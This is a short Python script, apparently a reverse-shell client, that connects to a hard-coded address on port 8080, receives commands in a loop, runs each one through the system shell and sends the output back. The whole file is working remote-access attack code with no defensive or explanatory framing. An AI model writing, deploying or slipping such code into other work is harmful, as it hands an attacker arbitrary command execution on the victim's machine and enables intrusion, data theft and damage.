import socket
import subprocess


def connect():
    Mysocket = socket.socket()
    Mysocket.connect(('192.168.153.128', 8080))

    while True:
        command = Mysocket.recv(1024)
        CMD = subprocess.Popen(command.decode(), shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        Mysocket.send(CMD.stdout.read())
        Mysocket.send(CMD.stderr.read())

def main():
    connect()


if __name__ == '__main__':
    main()